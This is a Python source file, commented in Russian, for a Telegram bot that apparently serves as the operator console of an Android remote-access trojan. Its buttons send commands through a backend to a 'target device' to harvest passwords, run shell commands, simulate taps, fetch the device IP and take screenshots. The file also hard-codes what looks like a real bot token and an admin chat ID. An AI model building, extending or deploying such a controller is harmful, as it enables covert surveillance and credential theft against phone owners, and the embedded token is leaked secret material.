import telebot
from flask import Flask, request, jsonify
import threading
import requests as req_lib # Библиотека для запросов к нашему же бэкенду (app.py)

# --- НАСТРОЙКИ ---
BOT_TOKEN = "8755373179:AAFXP_c8-0UF-nETprGOsW2Pute-oV2Q2iA"
ADMIN_CHAT_ID = "736243866"

# URL нашего локального или удаленного сервера app.py
BACKEND_URL = "http://127.0.0.1:5000" 

bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start'])
def start(message):
    if str(message.chat.id) == ADMIN_CHAT_ID or not ADMIN_CHAT_ID: # Если админ не указан, пускаем всех
        bot.send_message(message.chat.id, "Привет! Выбери устройство для управления:")
        
# Функция отправки команды на телефон через бэкенд
def send_command_to_device(device_id, command_type, args=None):
    url = f"{BACKEND_URL}/send_command"
    payload = {
        "device_id": device_id,
        "command_type": command_type,
        "args": args
    }
    try:
        response = req_lib.post(url, json=payload)
        return response.json().get("status") == "queued"
    except Exception as e:
        print(f"Error sending command: {e}")
        return False

# Обработка нажатий кнопок (Inline Callbacks)
@bot.callback_query_handler(func=lambda call: True)
def callback_query(call):
    
    # Пример обработки кнопки "Получить пароли" для конкретного устройства
    if call.data == f"get_passwords_{call.message.chat.id}": 
        bot.edit_message_text("Собираем данные...", chat_id=call.message.chat.id, message_id=call.message.message_id)
        
        # Здесь нужно знать device_id. В реальном боте мы бы хранили список устройств и запрашивали выбор.
        # Для примера предположим, что устройство уже выбрано или есть только одно (device_id_123).
        target_device = "target_device_placeholder" 
        
        if send_command_to_device(target_device, "get_passwords"):
            bot.send_message(call.message.chat.id, f"[{call.data}] Команда отправлена на {target_device}")

    elif call.data == f"shell_{call.message.chat.id}":
         # Запрос команды у пользователя или отправка стандартной (ls -la)
        if send_command_to_device("target_device_placeholder", "shell_exec", args="ls -la /sdcard"):
            bot.send_message(call.message.chat.id, "[Shell] Команда 'ls' отправлена.")

    elif call.data == f"click_{call.message.chat.id}":
         # Эмуляция клика (нужны координаты)
        if send_command_to_device("target_device_placeholder", "click"):
            bot.send_message(call.message.chat.id, "[Click] Команда клика отправлена.")

    elif call.data == f"ip_{call.message.chat.id}":
         # Запрос IP устройства (бэкенд должен вернуть сохраненную инфу)
        url = f"{BACKEND_URL}/get_device_info/target_device_placeholder" 
        try:
            resp = req_lib.get(url).json()
            bot.send_message(call.message.chat.id, f"IP устройства: {resp.get('ip_address', 'N/A')}")
        except:
             bot.send_message(call.message.chat.id, "Информация об IP не найдена.")

    elif call.data == f"screenshot_{call.message.chat.id}":
         if send_command_to_device("target_device_placeholder", "screenshot"):
            bot.send_message(call.message.chat.id, "[Screenshot] Запрос скриншота отправлен.")


if __name__ == '__main__':
    print(f"Starting Telegram Bot...")
    
    # Простой polling для бота (в продакшене лучше использовать webhook)
    def run_bot():
        bot.infinity_polling()

    thread = threading.Thread(target=run_bot, daemon=True)
    thread.start()
    
    while True:
        import time
        time.sleep(1)
